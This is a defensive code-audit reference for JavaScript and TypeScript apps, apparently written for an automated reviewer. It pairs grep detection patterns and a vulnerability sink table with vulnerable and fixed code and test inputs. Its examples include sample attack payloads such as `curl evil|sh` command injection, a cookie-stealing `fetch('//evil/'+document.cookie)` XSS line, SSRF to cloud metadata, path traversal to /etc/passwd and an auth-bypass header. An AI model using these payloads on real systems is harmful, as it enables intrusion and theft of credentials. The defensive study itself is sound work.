# JavaScript / TypeScript (Node, Express, NestJS, Next.js, React, Angular, Vue, Svelte)

Load when the repo has `package.json`, `*.js/*.ts/*.jsx/*.tsx/*.vue/*.svelte`, or a Next.js/NestJS/Express server.

## Grep first

```bash
JS=(-g '!node_modules' -g '!dist' -g '!.next' -g '!*.min.js' --type-add 'web:*.{js,jsx,mjs,cjs,ts,tsx,mts,cts,vue,svelte,astro,html,ejs,hbs,pug}' -t web)
# Code exec, shell, deserialization, dynamic require
rg -n "${JS[@]}" \
  -e '\beval\(' -e 'new Function\(' -e 'set(Timeout|Interval)\(\s*[`"'\'']' \
  -e 'vm2?\.(runIn|Script|compileFunction)|from .vm2.|require\(.vm2.\)' -e 'child_process' \
  -e '(^|[^.\w])(exec|execFile|spawn)(Sync)?\(' -e 'shell:\s*true' -e 'require\(\s*[^"'\''`]' -e 'import\(\s*[^"'\''`]' \
  -e 'node-serialize|serialize-javascript|funcster' -e 'yaml\.load\(' -e '\.unserialize\(' .

# XSS escape hatches (React/Angular/Vue/Svelte/DOM/server templates)
rg -n "${JS[@]}" -e 'dangerouslySetInnerHTML' -e 'bypassSecurityTrust' -e 'v-html' \
  -e '\{@html' -e '\.(inner|outer)HTML\s*=' -e 'insertAdjacentHTML' -e 'document\.write' \
  -e '(location(\.href)?|window\.open)\s*(=|\()\s*[a-zA-Z_]' -e "addEventListener\(\s*['\"]message" \
  -e '<%-|\{\{\{|!\{' -e 'withNoXsrfProtection' -e 'href=\{?[^"]*(req|params|query|user|url)' .

# Injection / traversal / SSRF / redirects / proto pollution / ReDoS / XXE / zip
rg -n "${JS[@]}" -e '\$where' -e '\.find(One|OneAndUpdate)?\(\s*req\.(body|query)' -e 'sanitizeFilter' \
  -e '(query|raw|\$queryRawUnsafe|\$executeRawUnsafe)\(\s*`' -e 'sequelize\.query\(' -e 'Prisma\.raw\(' \
  -e '(?i)["'\''`](SELECT|INSERT|UPDATE|DELETE)\b[^"'\''`]*["'\''`]\s*\+' -e '\+\s*req\.(query|body|params)' -e '(?i)ORDER BY ["'\''`]?\s*\+' \
  -e 'Object\.(keys|entries)\(\s*req\.body' -e 'for\s*\(.*\bin\s+req\.body' \
  -e 'sendFile\(|createReadStream\(|readFile(Sync)?\(' -e 'path\.join\([^)]*req\.' \
  -e '(axios|fetch|got|request|needle|superagent|undici)[.\w]*\([^)]*req\.(body|query|params)' \
  -e '(res|reply)\.redirect\(' -e '(_|lodash|\$)\.(set|extend)\(' \
  -e '(?i)(deep)?merge\w*\(|defaultsDeep|setWith|zipObjectDeep' -e 'for\s*\(const \w+ (of|in) Object\.keys\(\s*\w+\s*\)' -e 'Object\.assign\([^,]+,\s*req\.' -e '__proto__|constructor\.prototype' \
  -e 'new RegExp\(' -e 'noent:\s*true' -e 'adm-zip|extractAllTo|unzipper|tar\.x\(' .

# Weak randomness / timing / cookies
rg -n "${JS[@]}" -e 'Math\.random\(' -e '(token|secret|signature|hmac|apiKey)\w*\s*(===?|!==?)\s*(req|request|ctx|body|headers?|params|query|input|provided|supplied|given|expected|stored|saved|actual|config|process|settings|this|user|record|row|\w*([Tt]oken|[Ss]ecret|[Ss]ignature|[Hh]mac|[Kk]ey|[Hh]ash|[Dd]igest|[Ss]ig))\b' \
  -e 'httpOnly:\s*false|secure:\s*false|sameSite:\s*.none' -e 'rejectUnauthorized:\s*false|NODE_TLS_REJECT_UNAUTHORIZED' .

# Auth, JWT, CSRF, CORS, Next.js
rg -n "${JS[@]}" -e 'jwt\.decode\(' -e 'jwt\.verify\(\s*[^,()]+,\s*[^,()]+\)' -e "'none'" \
  -e 'origin:\s*(true|\x27\*\x27|"\*")' -e 'credentials:\s*true' -e 'csurf' \
  -e "(?i)Access-Control-Allow-Origin['\"],\s*[a-zA-Z_]\w*" -e "(?i)Access-Control-Allow-Credentials['\"],\s*['\"]?true" \
  -e "'use server'|\"use server\"" -e 'x-middleware-subrequest' -e 'NEXT_PUBLIC_' \
  -e 'dangerouslyAllowSVG|remotePatterns|hostname:\s*["\x27]\*\*' -e 'whitelist:\s*false|ValidationPipe\(\)' .
# Route inventory (incl. sub-routers like invoiceRouter.get) for the authz pass
rg -n "${JS[@]}" -e '\b\w*([Rr]outer|app|server)\.(get|post|put|patch|delete|all|use|route)\(' -e '@(Get|Post|Put|Patch|Delete)\(' .
rg -n -o --hidden -g '.env*' -e 'NEXT_PUBLIC_\w*(SECRET|KEY|TOKEN|PASSWORD|PRIVATE)' .   # report key names only, never values
rg -n "${JS[@]}" 'ValidationPipe\(' . | rg -v 'whitelist'   # Nest: without whitelist/forbidNonWhitelisted extra DTO fields reach the ORM
rg -n "${JS[@]}" -e '\.\.\.\s*(dto|body|input|data|req\.body)\b' -e 'introspection:\s*true|playground:\s*true|graphiql:\s*true' .   # spread into ORM writes; GraphQL dev surfaces
# APPS WITHOUT EXPRESS (hand-rolled node:http, Fastify-like or custom routers). The lines above key on `req.`; these do not.
rg -n "${JS[@]}" -e '\brouter\.(add|get|post|put|patch|delete)\(|createServer\(' -e '\.(add|register|handle|on)\(\s*["\x27](GET|POST|PUT|PATCH|DELETE)["\x27]' .   # route inventory for hand-written routers: every line is a row in the API inventory table
rg -n "${JS[@]}" -e 'Object\.assign\(\s*[\w.\[\]]+\s*,\s*[^{\s)]' .   # mass assignment: is argument 2 the parsed request body (`Object.assign(project, parseJson(ctx.body))`)?
rg -n "${JS[@]}" -e '\.(get|find\w*|load|fetch|read)\(\s*(String\(|Number\(|parseInt\()?\s*\w+(\.\w+)*\.(params|args)\b' .   # by-id lookups (`store.get(ctx.params.id)`): is the result checked against the caller's tenant or owner?
rg -n -i "${JS[@]}" -e 'setHeader\(\s*["\x27](set-cookie|access-control-allow-origin)' -e 'samesite=none' .   # CORS and cookies set by hand, lower-case header names: reflected origin? cookie flags in the string?
rg -n "${JS[@]}" -e '\bhttps?\.(get|request)\(\s*[^"\x27\s)]' -e '(^|[^.\w>])fetch\(\s*[^"\x27\s)]' -e 'require\(\s*["\x27](node:)?https?["\x27]\s*\)' .   # outbound request with a variable URL (SSRF); the require line finds files that call Node core http through an alias
rg -n "${JS[@]}" -e 'new Function\(|\bvm\.(run|Script|compile)|child_process|(^|[^.\w])spawn(Sync)?\(|execSync\(' .   # code and command execution wherever it sits (plugin loaders, MCP transports, tool runners)
rg -n "${JS[@]}" -e 'new RegExp\(\s*[^"\x27/\s)]' .   # a regular expression built from a variable: request input here is ReDoS and regex injection
rg -n "${JS[@]}" -e 'for\s*\(\s*(const|let|var)\s+\w+\s+in\b' .   # hand-written recursive copy or merge: does it skip __proto__, constructor and prototype, and who supplies the source object?
rg -n "${JS[@]}" -g '*tool*' -g '**/tools/**' -g '*workspace*' -g '*upload*' -g '*file*' -g '*patch*' -g '*artifact*' -e 'path\.(join|resolve)\(' .   # paths built in tool, workspace and file helpers: is the result checked to stay under the root AFTER resolving?
rg -n "${JS[@]}" -e '\benv\s*:\s*(\{\s*\.\.\.process\.env|process\.env\b)|\b(PATH|HOME|cwd)\s*:\s*[^"\x27\s]' -e '(exec(File)?(Sync)?|spawn(Sync)?)\(\s*["\x27](git|npm|npx|pnpm|yarn|curl|tar|ssh|wget|docker)["\x27]' .   # child process environment and search path (CWE-426/427), and commands whose user-chosen arguments could start with a dash (CWE-88)
rg -n "${JS[@]}" -e '<component\s+:is=|resolveDynamicComponent|runtimeCompiler|server:defer|<Nuxt(Island|ClientFallback)\b' -e 'distDir\s*:' -e '["\x27]use cache|unstable_cache\(|(defineC|c)ached(EventHandler|Function)\(' .   # server islands (props are request input), build folder below the static root, framework caches (web-frontend-and-middleware.md §12)
rg -n "${JS[@]}" -e 'new ReadableStream\(|new WebSocketServer\(|\.on\(\s*["\x27]upgrade' .   # streams and sockets: do they stop when the client leaves, and does each socket have an error handler?
rg -n -g 'package.json' -e '"(next|react|react-server-dom-\w+|nuxt|astro|hono|@hono/node-server|sharp)"\s*:' .   # framework versions to compare with the current advisories; the lockfile has the version that is really installed
rg -n -g '*.{js,ts,mjs,cjs,jsx,tsx,json,jsonc,sh,yml,yaml}' -g '*Dockerfile*' -g '!node_modules' -e 'deno\s+(run|serve|task|test|x)\b.*(\s-A\b|--allow-all\b|--allow-(run|ffi)(\s|"|$))' -e 'new Deno\.Command|Deno\.dlopen|Bun\.spawn(Sync)?\(|bun:ffi|\$`[^`]*\{\s*raw:' .   # Deno permissions that switch off the sandbox, Deno/Bun process and native calls, unescaped Bun shell text
rg -n -g '*.{js,ts,mjs,cjs}' -g '!node_modules' -e 'Buffer\.allocUnsafe(Slow)?\(|new Buffer\(' -e '^(export\s+)?(let|var)\s+\w*([uU]ser|[tT]enant|[sS]ession|[rR]equest|[tT]oken)\w*|^(export\s+)?const\s+\w*([uU]ser|[tT]enant|[sS]ession)\w*\s*=\s*(new (Map|Set)|\{|\[|reactive\(|ref\()' .   # leftover memory in buffers, state shared between requests
rg -n -g '*.{js,ts,mjs,cjs}' -g '!node_modules' -e '\bsharp\(|dangerouslyAllowSVG|sharp\.(un)?block\(|gm\(|node-canvas|pdfjs|libreoffice|fluent-ffmpeg' -e 'new (VM|NodeVM)\(|isolated-vm|vm\.runIn|expr-eval|jsonata|mathjs|safe-eval|static-eval' .   # native parsers on user files, formula and workflow evaluators
```

Grep misses hand-written helpers: also read any recursive merge/clone/`set(path)` helper in `utils/`/`lib/`, and every SQL builder that joins strings.

## Sink table

| Sink / pattern | Vulnerability (CWE) | How an attacker exploits it | Safe replacement |
|---|---|---|---|
| `eval`, `new Function`, `setTimeout(string)`, `vm.run*`, `vm2` | Code injection (CWE-94/95) | Sends `require('child_process').execSync('id')`; `vm` is not a sandbox (`this.constructor.constructor('return process')()`); `vm2` is discontinued with known escapes | Remove; use a parser/lookup table; for untrusted code, an isolated process/container (or `isolated-vm`), not `vm`/`vm2` |
| `child_process.exec/execSync`, `spawn/execFile(...,{shell:true})` | OS command injection (CWE-78) | `file=a.png;curl evil\|sh` | `execFile`/`spawn` with args array, no shell; validate; `--` before user args if the tool honors it, else reject leading `-` (CWE-88) |
| `execFile`/`spawn` options: `env: {...process.env}`, `PATH`/`HOME`/`cwd` set to a workspace or upload folder; argv values chosen by a user or a model | Untrusted search path (CWE-426/427), secrets handed to the child, argument injection (CWE-88) | Drops a file named `npm` or `git`, a `.npmrc` or a `.gitconfig` into the folder the command runs in, and the tool runs it or obeys it; passes `--upload-pack=...` or `-o ...` as a "branch name"; a build script prints the inherited API keys | Absolute binary path or a `PATH` of fixed system directories; `HOME` and `cwd` outside anything users, agents or repositories can write (or a throwaway empty directory); an explicit minimal `env`; `--` before operands and reject values starting with `-` (fix-playbooks-code.md §3) |
| `node-serialize.unserialize`, `js-yaml` <4 `load`, `serialize-javascript` output eval'd | Deserialization (CWE-502) | IIFE `_$$ND_FUNC$$_function(){...}()` runs on parse | `JSON.parse` + schema (zod/ajv/valibot); js-yaml 4 `load` (safe schema) |
| React Server Components (`react-server-dom-*` 19.x, also inside Next.js and other frameworks) | Deserialization RCE (CWE-502): CVE-2025-55182 "React2Shell", CVE-2026-126187, and GHSA-673q-mjm6-r5xr in Next.js `use cache`; several DoS and source-leak CVEs between them | One crafted request without login runs code on the server. An app **without any server function of its own** can be affected too | Take the newest patch of your release line from the vendor advisory. Minimum known here (December 2026): `react-server-dom-*` 19.0.9 / 19.1.10 / 19.2.9 / 19.3.1; Next.js 16.5.2 or 15.5.31. The first fixes (19.0.1, 19.1.2, 19.2.1) are **not** enough. The December 2026 Next.js release has fixes for 15.5 and 16.5 only: an older line is a finding. Read the lockfile, not `package.json` |
| Next.js middleware-only auth | Auth bypass, CVE-2025-29927 (CWE-285/863) | Sends `x-middleware-subrequest: middleware` (value varies by version) so middleware is skipped on self-hosted `next start` | Upgrade (12.3.5/13.5.9/14.2.25/15.2.3+, verify current advisory); strip the header at the edge; re-check auth in route handlers, Server Actions, and data layer. Those versions fix this one flaw only. Since December 2026 Next.js no longer treats middleware (proxy) bypasses as vulnerabilities ("Proxy is not an authorization boundary"): a missing check in the handler is the app's own finding |
| `'use server'` functions | Missing authz (CWE-862) | Server Actions are public POST endpoints; attacker calls them with any args. A redirect chain that ends at a foreign host can carry internal headers along | Auth + ownership check + schema validation inside every action; redirect only to fixed paths of your own that do not redirect further out; Next.js as above |
| Server islands and server components with props (Nuxt, Astro) | Unauthorised component or code execution (CWE-470, CWE-94) | Island props arrive in a request the attacker can write: `{"as":"iframe"}` picks another element or component; with Nuxt's `runtimeCompiler` on, a `template` prop runs as code | Declare and validate every prop; a prop never chooses a component (`:is`, `as`) unless it is looked up in a fixed list; `inheritAttrs: false`; `runtimeCompiler` off; permission check inside the island; Nuxt 4.5.1 / 3.21.10 or later |
| Next.js `distDir` below `public/` or another served folder | Exposed build files (CWE-552) | Downloads server code and the key that protects values bound to Server Actions | Keep the default `.next`; never serve the build folder; after exposure rebuild with a new key and rotate the secrets in it |
| Streaming handler, `ws` server, `upgrade` event | Memory or process exhaustion (CWE-400, CWE-755) | A HEAD request starts a stream nobody reads and it fills the memory; a broken socket without an `error` listener ends the whole process | Stop producing when `request.signal` aborts or the client disconnects; produce on demand (`pull`); a HEAD handler without a body; `socket.on('error', ...)` before anything else |
| Mongo `find(req.body)`, `$where`, `$regex` from input | NoSQL injection (CWE-943) | JSON body `{"password":{"$ne":null}}` logs in (JSON bodies carry objects even when the query parser is `simple`); `$where` runs JS | Schema-validate to primitives (zod `z.string()`), `{ $eq: x }`, `mongoose.set('sanitizeFilter', true)`; never `$where`. `express-mongo-sanitize` is unmaintained and breaks on Express 5 (`req.query` is a getter): verify before recommending |
| `` sequelize.query(`...${x}`) ``, `$queryRawUnsafe`, knex `.raw(str)`, `Prisma.raw(x)` | SQL injection (CWE-89) | `' OR 1=1--`, `UNION SELECT` | Bind params: `replacements`/`bind`, Prisma tagged `` $queryRaw`...${x}` `` (never `$queryRawUnsafe`/`Prisma.raw` with input), knex `.raw('?',[x])`; identifiers via allowlist |
| `_.merge/defaultsDeep/set`, hand-written recursive merge/clone/`deepMerge`, `obj[k1][k2]=v` | Prototype pollution (CWE-1321) | `{"__proto__":{"isAdmin":true}}` or `constructor.prototype`; can chain to RCE via `child_process` options/template gadgets | `Map`, `Object.create(null)`, block `__proto__`/`constructor`/`prototype` keys, schema-validate, `node --disable-proto=delete` |
| `new RegExp(user)`, nested quantifiers `(a+)+` | ReDoS (CWE-1333) | Crafted input pins the event loop for seconds per request | Escape input, bounded patterns, `re2` package, input length cap |
| `axios/fetch(userUrl)`, Next `images.remotePatterns: '**'` | SSRF (CWE-918) | `http://169.254.169.254/latest/meta-data/...`, `http://localhost:6379`, redirect to internal | Allowlist hosts; resolve and block private/link-local ranges; disable redirects; egress firewall |
| `res.sendFile(req.query.f)`, `fs.readFile(path.join(base, x))` | Path traversal (CWE-22) | `../../etc/passwd`, `%2e%2e%2f`, absolute path (`path.join` does not confine; `path.resolve(base, '/etc/x')` returns `/etc/x`) | `res.sendFile(name, {root})`; `path.resolve` + `startsWith(base + path.sep)` (+ `fs.realpath` if symlinks possible); ID-to-file map |
| `adm-zip extractAllTo`, `tar`/`unzipper` with entry paths | Zip-slip (CWE-22) / bomb (CWE-409) | Entry `../../app/server.js`, symlink entries | Current library versions, per-entry resolve+prefix check, reject links, cap total size/entries |
| `res.redirect(req.query.next)`, `location.href = param` | Open redirect (CWE-601) / DOM XSS | `?next=//evil.com` or `/\evil.com` for phishing / OAuth token theft | Only same-origin relative paths: `new URL(next, ORIGIN).origin === ORIGIN`; or map of named destinations |
| `Math.random()` for tokens, IDs, OTPs | Weak PRNG (CWE-338) | V8 xorshift state recoverable from outputs | `crypto.randomBytes(32)`, `crypto.randomUUID()`, `crypto.getRandomValues` |
| `token === req.headers['x-sig']` | Timing side channel (CWE-208) | Byte-by-byte guessing of HMAC/API keys | `crypto.timingSafeEqual` on equal-length Buffers (compare HMACs of both) |
| `window.addEventListener('message', e => ...)` without `e.origin` check; `postMessage(data, '*')` | DOM XSS / data leak (CWE-346) | Attacker frame posts commands or receives secrets | Exact `e.origin` allowlist; explicit target origin |
| libxmljs `parseXml(x, {noent:true})` | XXE (CWE-611) | `<!ENTITY e SYSTEM "file:///etc/passwd">` | Leave `noent` off; prefer non-DTD parsers |
| `jwt.decode()` used for auth; `verify` without `algorithms` | Improper signature verification (CWE-347) | Forged unsigned token, `alg:none`, RS256-to-HS256 key confusion | `jwt.verify(t, key, {algorithms:['RS256'], issuer, audience})` or `jose.jwtVerify` |
| `dangerouslySetInnerHTML`, `v-html`, `{@html}`, `bypassSecurityTrust*`, `innerHTML` | XSS (CWE-79) | `<img src=x onerror=fetch('//evil/'+document.cookie)>` | Render as text; DOMPurify for rich HTML; Trusted Types CSP |
| `href={userUrl}`, `link.href = item.url`, `setAttribute('href', url)` | XSS via `javascript:` (CWE-79) | `javascript:alert(document.domain)` | Allow only `http(s):`/`mailto:` after `new URL()` parse |
| Pug/EJS/Handlebars/Nunjucks `compile(userTemplate)`; `res.render(view, req.query)` (EJS options pollution) | SSTI (CWE-1336) | `{{range.constructor("return process")()}}` style payloads; passing whole `req.query`/`req.body` as render locals lets EJS read options like `outputFunctionName` (version-dependent, verify) | Never compile user templates; pass only picked user fields as variables |
| EJS `<%-`, Handlebars `{{{ }}}`, Pug `!{}` / `!=` | XSS (CWE-79) | Unescaped output of user data | `<%=`, `{{ }}`, `#{}` |
| `cors({origin:true, credentials:true})`; hand-set `res.setHeader('Access-Control-Allow-Origin', req.headers.origin)` + `Allow-Credentials: true` | CORS misconfig (CWE-942) | Any site reads authenticated API responses | Exact origin allowlist (`Set.has(origin)`), `Vary: Origin` |
| Dynamic column list from body keys: `for (k in req.body) sql += k + '=?,'`, `Object.keys(req.body).map(...)` | Mass assignment (CWE-915) + SQL injection via identifiers (CWE-89) | `{"role":"admin"}` sets privileged columns; a key like `name=(SELECT ...)--` injects because identifiers can't be bound | Fixed allowlist of updatable fields mapped to column names; bind values only |
| `ValidationPipe()` without `whitelist`, `Object.assign(entity, req.body)` | Mass assignment (CWE-915) | `{"role":"admin"}` in PATCH | DTOs with `whitelist:true, forbidNonWhitelisted:true`; pick fields explicitly |
| `NEXT_PUBLIC_*` secrets | Secret exposure (CWE-200) | Read from client bundle | Server-only env, `import 'server-only'` |
| Deno with `-A`, or `--allow-run` / `--allow-ffi` without a list | Sandbox switched off (CWE-276/78) | Started programs and native libraries run outside Deno's permissions, so injected code gets everything. Deno's documentation says to treat both like `--allow-all` | Name hosts, paths and programs (`--allow-run=git`, never `deno` or a shell). One layer only: hostile code needs a container or VM. Keep Deno current: `shell: true` injection fixed in 2.7.2, macOS path bypass in 2.7.14, `loadEnvFile` in 2.8.1 |
| Bun shell `{ raw: x }`, `` $`bash -c "${x}"` `` | Command injection (CWE-78/88) | Bun escapes values by default; `raw` and a second shell switch that off. A value starting with `-` is still an option | Plain `${x}`, no second shell, `--` before values or refuse a leading `-` |
| `Buffer.allocUnsafe(n)` sent before it is completely filled | Uninitialised memory sent out (CWE-908) | The unfilled part holds old data of the process: tokens, other users' requests | `Buffer.alloc(n)`, or send `buf.subarray(0, written)`. Test: a short input gives an answer without extra bytes |
| `sharp(upload)`, `next/image` with `dangerouslyAllowSVG`, ImageMagick, ffmpeg, LibreOffice on user files | Native parser with too many formats (CWE-1188/787) | The library picks the format from the content, not the name; a rare format or SVG reaches a memory bug with the server's rights. Next.js image optimisation: critical, fixed in 15.5.28 and 16.4.1, needs sharp 0.35.5 or later (GHSA-2464-fhr4-w9xw) | Check the sharp version in the lockfile; allow only the formats you need; SVG off; `VIPS_BLOCK_UNTRUSTED=1`; convert in a separate process without secrets and network |
| Module-level `let currentUser`, or a store created once in server-rendered React/Vue/Svelte | Shared state between requests (CWE-362/488) | Only load is needed: request B overwrites the value while A waits, and A gets B's data | `AsyncLocalStorage`, a store per request, or arguments. Test: two users in parallel, assert no crossover |
| Formulas, filters or workflow steps written by users, run by `vm`, `vm2`, `expr-eval` or a syntax filter in the same process | Sandbox escape (CWE-94/693) | A language feature the filter forgot reaches the `Function` constructor and runs code with the server's secrets | A small language with a fixed list of functions, or a separate container without secrets and network. Treat "may edit a workflow" as "may run code" |

## Key classes: vulnerable vs fixed

**Command injection** – attacker appends `; rm -rf /` or `$(curl evil|sh)` to the filename.
```js
// Vulnerable
exec(`convert ${req.body.file} out.png`);
// Fixed: no shell, and never hand a user-chosen name to ImageMagick (it parses
// prefixes like `msl:`/`|cmd` and leading `-` options); use the server-side path
const src = path.join(UPLOAD_DIR, `${upload.id}.png`);   // server-generated name
execFile('convert', [src, 'out.png'], { shell: false, timeout: 10_000 });
```

**NoSQL injection** – body `{"user":"admin","pass":{"$ne":null}}` matches any password.
```js
// Vulnerable
User.findOne({ user: req.body.user, pass: req.body.pass });
// Fixed
mongoose.set('sanitizeFilter', true);            // wraps $-operators in $eq
const { user, pass } = LoginSchema.parse(req.body); // zod: z.string()
const u = await User.findOne({ user: { $eq: user } });
if (!u || !(await argon2.verify(u.hash, pass))) throw new Unauthorized();
```

**Prototype pollution** – `{"__proto__":{"isAdmin":true}}` makes every object `isAdmin`.
```js
// Vulnerable
_.merge(config, JSON.parse(req.body.prefs));
// Fixed
const prefs = PrefsSchema.strict().parse(req.body.prefs); // known keys only
const config = Object.assign(Object.create(null), defaults, prefs);
```

**Path traversal** – `?f=../../../app/.env` reads secrets.
```js
// Vulnerable
res.sendFile(path.join(__dirname, 'uploads', req.query.f));
// Fixed
const base = path.resolve(__dirname, 'uploads');
const p = path.resolve(base, String(req.query.f));
if (!p.startsWith(base + path.sep)) return res.sendStatus(400);
res.sendFile(p);  // or res.sendFile(name, { root: base, dotfiles: 'deny' })
```

**SSRF** – webhook URL `http://169.254.169.254/latest/meta-data/iam/security-credentials/` leaks cloud creds.
```js
// Vulnerable
const r = await axios.get(req.body.url);
// Fixed
const u = new URL(req.body.url);
if (u.protocol !== 'https:' || !ALLOWED_HOSTS.has(u.hostname)) throw new BadRequest();
const addrs = await dns.promises.lookup(u.hostname, { all: true });
if (addrs.some(a => ipaddr.process(a.address).range() !== 'unicast')) throw new BadRequest(); // process() unwraps ::ffff:a.b.c.d
const r = await axios.get(u.href, { maxRedirects: 0, timeout: 5000 });
// Pin the resolved IP (custom lookup/agent) to defeat DNS rebinding.
```

**JWT verification** – token with `"alg":"none"` or HS256 signed with the public key is accepted.
```js
// Vulnerable
const claims = jwt.decode(token);               // no signature check
jwt.verify(token, publicKeyOrSecret);            // algorithm not pinned
// Fixed
const claims = jwt.verify(token, publicKey, {
  algorithms: ['RS256'], issuer: ISS, audience: AUD, clockTolerance: 5 });
```

**Next.js middleware-only auth (CVE-2025-29927)** – `x-middleware-subrequest` header skips `middleware.ts`, so `/admin` renders for anyone.
```ts
// Vulnerable: middleware.ts is the only gate
export function middleware(req: NextRequest) { if (!req.cookies.get('session')) return NextResponse.redirect(new URL('/login', req.url)); }
// Fixed: upgrade, AND enforce in the data layer / handler / Server Action (file starts with 'use server')
export async function deleteUser(id: string) {
  const s = await getSession(); if (!s || s.role !== 'admin') throw new Error('forbidden');
  await db.user.delete({ where: { id: z.string().uuid().parse(id) } });
}
```

**React XSS** – stored comment `<img src=x onerror=...>` executes for every viewer.
```jsx
// Vulnerable
<div dangerouslySetInnerHTML={{ __html: comment.body }} />
// Fixed
<div>{comment.body}</div>
// or, if rich HTML is required:
<div dangerouslySetInnerHTML={{ __html: DOMPurify.sanitize(comment.body) }} />
```

**ReDoS** – `"a".repeat(30)+"!"` against `/^(a+)+$/` blocks the event loop.
```js
// Vulnerable
new RegExp(req.query.pattern).test(s); /^([a-zA-Z0-9]+\s?)*$/.test(input);
// Fixed
const RE2 = require('re2'); new RE2(String(req.query.pattern).slice(0, 200)).test(s.slice(0, 10_000)); // linear-time engine
s.includes(String(req.query.q));                       // if the user only needs substring search, don't build a regex
/^[a-zA-Z0-9]+(?: [a-zA-Z0-9]+)* ?$/.test(input.slice(0, 1000)); // unambiguous: each repetition must start with a space
```

**Open redirect**: `/login?next=//evil.com/phish` sends the user to a look-alike page after login.
```js
// Vulnerable
res.redirect(req.query.next);
// Fixed
const u = new URL(String(req.query.next ?? '/'), 'https://app.example.com');
res.redirect(u.origin === 'https://app.example.com' ? u.pathname + u.search : '/');
```

## Framework secure defaults and how they get disabled

| Framework | Default | Disabled by |
|---|---|---|
| React | JSX text escaped | `dangerouslySetInnerHTML`, `ref.current.innerHTML`, user `href`/`src` (React 19 blocks `javascript:` URLs, older versions warn only; verify version) |
| Next.js | Server Components; Server Actions get Origin/Host check | `serverActions.allowedOrigins` too broad; auth only in middleware; secrets in `NEXT_PUBLIC_*`; `images.remotePatterns` wildcard, `dangerouslyAllowSVG: true` |
| Angular | Sanitizes HTML/style/URL; HttpClient XSRF header | `DomSanitizer.bypassSecurityTrust*`, `ElementRef.nativeElement.innerHTML`, `withNoXsrfProtection()`, JIT/server-built templates |
| Vue | `{{ }}` and `:attr` escaped | `v-html`, `innerHTML` in render fns, user string as `template`, `:href` with user URL |
| Svelte/SvelteKit | Escaped `{expr}`; SvelteKit form-action CSRF origin check | `{@html}`, `csrf: { checkOrigin: false }` (SvelteKit 1/2; newer versions use `trustedOrigins`, verify) |
| Express | Nothing (no headers, no CSRF, no body limits beyond parser defaults) | Need `helmet()`, CSRF (csurf is deprecated: use `csrf-csrf` or Fetch Metadata/Origin checks), rate limit; Express 5 `query parser` default is `simple` (no nested objects); `app.set('query parser','extended')` re-enables `?a[$ne]=`; JSON bodies always allow objects. Express 5 `req.query` is read-only (sanitizer middleware that reassigns it fails) |
| NestJS | Nothing for mass assignment | Must set `new ValidationPipe({whitelist:true, forbidNonWhitelisted:true, transform:true})`; guards missing on controllers; `@Public()` decorators |
| Mongoose | `strictQuery` / `sanitizeFilter` off by default (version-dependent) | Enable `sanitizeFilter: true` globally |
| Node runtime | Full FS/process access | Use permission model `--permission --allow-fs-read=...` (stable in Node 22.13+/23.5+; verify) |
| Express `req.query` / `req.body` types | No type guarantee: `?role=a&role=b` gives an array, `?role[x]=1` an object (extended parser), a JSON body any type the client likes | Code that assumes a string (`===`, `.length`, `.includes`, a value passed straight into a DB filter or `parseInt`); validate every route input with a schema (exact types, unknown fields rejected) |
| Express `trust proxy` | Off: `req.ip` is the socket address | `app.set('trust proxy', true)` trusts every hop, so `X-Forwarded-For` decides `req.ip` (and forwarded headers decide `req.protocol`, `req.hostname`): rate limiters and IP allowlists keyed on `req.ip` are bypassed. Set the exact hop count or proxy addresses. Left off behind a real proxy, all clients share the proxy's address |
| `method-override` middleware | Not installed | `app.use(methodOverride('X-HTTP-Method-Override'))` or `methodOverride('_method')`: a POST runs as DELETE/PUT after the gateway, CORS and CSRF logic saw a POST |
| NestJS guards | None global: a controller or handler without `@UseGuards` is public | Register the auth guard globally (`APP_GUARD` provider) and opt out with an explicit `@Public()`. `app.useGlobalGuards()` does not cover gateways and microservices in hybrid apps, and guards written for HTTP need the right execution context for GraphQL resolvers and WebSocket gateways (verify against current docs) |
| Apollo Server / graphql-js / GraphQL Yoga | No depth, cost or alias limit in any of them. Apollo Server 4: introspection off when `NODE_ENV=production`, `csrfPrevention` on, HTTP batching off (verify for the installed version). Plain graphql-js handlers: introspection always on | `introspection: true`, `csrfPrevention: false`, `allowBatchedHttpRequests: true`, `NODE_ENV` unset in production, no depth/cost `validationRules`, `includeStacktraceInErrorResponses: true`, resolvers without per-field checks |
| `ws` / Socket.IO | `ws`: no origin check, no auth, very large default `maxPayload` (verify). Socket.IO v3+: CORS off unless configured (verify) | Cookie-authenticated upgrade with no origin check (`verifyClient` or the `upgrade` handler); `cors: { origin: '*' }` or `origin: true`; no auth in `io.use`; trusting `socket.handshake.query`; event handlers without a per-message permission check |

## Tools

```bash
semgrep --config p/javascript --config p/typescript --config p/react --config p/nodejsscan --config p/express .   # verify ruleset names in the registry
codeql database create db --language=javascript-typescript && codeql database analyze db codeql/javascript-queries:codeql-suites/javascript-security-extended.qls --format=sarif-latest -o js.sarif
# eslint-plugin-security: add `pluginSecurity.configs.recommended` to eslint.config.js (flat config, ESLint 9), then `npx eslint .`
#   key rules: detect-child-process, detect-eval-with-expression, detect-unsafe-regex, detect-non-literal-regexp, detect-non-literal-fs-filename
# also: eslint-plugin-react (react/no-danger), eslint-plugin-vue (vue/no-v-html), @angular-eslint
npm audit --omit=dev   # or: pnpm audit / yarn npm audit
npx osv-scanner -r .   # cross-ecosystem SCA
npm ls react-server-dom-webpack react-server-dom-turbopack react-server-dom-parcel next  # React2Shell / CVE-2025-29927 exposure
```
Supply chain: check `postinstall` scripts, lockfile drift, `npm ci --ignore-scripts` in CI, Socket.dev for typosquats/worm-style packages.

## Fix verification

- Command injection: test that input `a.png; touch /tmp/pwned` results in no `/tmp/pwned` and a 400 or literal-filename failure; assert `exec` is no longer imported (lint rule as test).
- NoSQL: POST `{"pass":{"$ne":null}}` and `{"user":{"$gt":""}}` expect 400/401, never 200.
- Prototype pollution: after sending `{"__proto__":{"polluted":1}}` and `{"constructor":{"prototype":{"polluted":1}}}`, assert `({}).polluted === undefined`.
- Traversal: request `../`, `..%2f`, `%2e%2e/`, absolute `/etc/passwd`, `..\\` expect 400/404.
- SSRF: unit test the validator with `127.0.0.1`, `0x7f000001`, `[::1]`, `169.254.169.254`, `localhost.evil.com` resolving to 127.0.0.1, and a 302 to internal. All must be rejected.
- JWT: tests with `alg:none`, HS256 signed with the RSA public key, expired, wrong `aud`. All must return 401.
- Next.js: request a protected route with `x-middleware-subrequest: middleware:middleware:middleware:middleware:middleware` and `src/middleware` variants and expect 401/redirect; call each Server Action unauthenticated and expect rejection.
- XSS: render component with `<img src=x onerror=alert(1)>` and `javascript:alert(1)` href; assert no `onerror` attribute / no `javascript:` in DOM (Testing Library).
